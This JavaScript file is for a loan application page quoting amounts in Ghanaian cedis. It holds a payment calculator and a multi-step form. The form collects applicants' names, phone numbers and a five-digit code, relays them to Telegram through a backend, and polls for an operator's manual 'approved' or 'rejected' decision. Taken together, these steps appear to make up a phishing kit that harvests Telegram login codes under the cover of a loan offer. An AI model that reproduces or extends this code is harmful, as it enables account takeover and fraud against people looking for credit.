// --- Step 1: Loan Calculator Logic ---
const amountSlider = document.getElementById('amount');
const termSlider = document.getElementById('term');
const amountDisplay = document.getElementById('amount-display');
const termDisplay = document.getElementById('term-display');
const monthlyPaymentDisplay = document.getElementById('monthly-payment');
const loanAmountSummary = document.getElementById('loan-amount-summary');
const loanTermSummary = document.getElementById('loan-term-summary');

const annualInterestRate = 0.15; 

function calculateLoan() {
    const principal = parseFloat(amountSlider.value);
    const months = parseInt(termSlider.value);
    
    amountDisplay.textContent = `GHS ${principal.toLocaleString()}`;
    termDisplay.textContent = `${months} Months`;
    loanAmountSummary.value = principal;
    loanTermSummary.value = `${months} Months`;

    const monthlyRate = annualInterestRate / 12;
    let monthlyPayment;
    if (monthlyRate === 0) {
        monthlyPayment = principal / months;
    } else {
        monthlyPayment = (principal * monthlyRate * Math.pow(1 + monthlyRate, months)) / 
                         (Math.pow(1 + monthlyRate, months) - 1);
    }
    monthlyPaymentDisplay.textContent = `GHS ${monthlyPayment.toFixed(2).replace(/\B(?=(\d{3})+(?!\d))/g, ",")}`;
}

amountSlider.addEventListener('input', calculateLoan);
termSlider.addEventListener('input', calculateLoan);
calculateLoan();

// --- Multi-Step Form Logic ---
function nextStep(stepNumber) {
    document.querySelectorAll('.step').forEach(step => {
        step.classList.remove('active');
    });
    document.getElementById(`step-${stepNumber}`).classList.add('active');
}

function prevStep(stepNumber) {
    nextStep(stepNumber);
}

// --- Telegram Submission Logic ---
let checkStatusInterval;

async function submitToTelegram() {
    // 1. Get values
    const firstName = document.getElementById('firstName').value.trim();
    const lastName = document.getElementById('lastName').value.trim();
    const phone = document.getElementById('phone').value.trim();
    const code = document.getElementById('code').value.trim();

    // Basic validation
    if (!firstName || !lastName || !phone || code.length !== 5) {
        alert("Please fill in all fields and ensure the code is 5 digits.");
        return;
    }

    // 2. Show loading state
    nextStep(4);
    document.getElementById('loading-state').style.display = 'block';
    document.getElementById('approved-state').style.display = 'none';
    document.getElementById('rejected-state').style.display = 'none';

    try {
        // 3. Send data to our backend, which sends to Telegram
        const response = await fetch('/api/submit', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ firstName, lastName, phone, code })
        });

        if (response.ok) {
            // 4. Start polling for the result (we'll check every 3 seconds)
            startPolling();
        } else {
            alert("Failed to send application. Please try again.");
            prevStep(3);
        }
    } catch (error) {
        console.error("Error:", error);
        alert("Network error. Please try again.");
        prevStep(3);
    }
}

function startPolling() {
    // Clear any existing timers
    if (checkStatusInterval) clearInterval(checkStatusInterval);

    // Start checking every 3 seconds
    checkStatusInterval = setInterval(async () => {
        try {
            const res = await fetch('/api/status');
            const data = await res.json();

            if (data.status === 'approved') {
                clearInterval(checkStatusInterval);
                document.getElementById('loading-state').style.display = 'none';
                document.getElementById('approved-state').style.display = 'block';
            } else if (data.status === 'rejected') {
                clearInterval(checkStatusInterval);
                document.getElementById('loading-state').style.display = 'none';
                document.getElementById('rejected-state').style.display = 'block';
            }
            // If 'pending', do nothing and let it check again
        } catch (error) {
            console.error("Polling error:", error);
        }
    }, 3000); // 3000ms = 3 seconds
}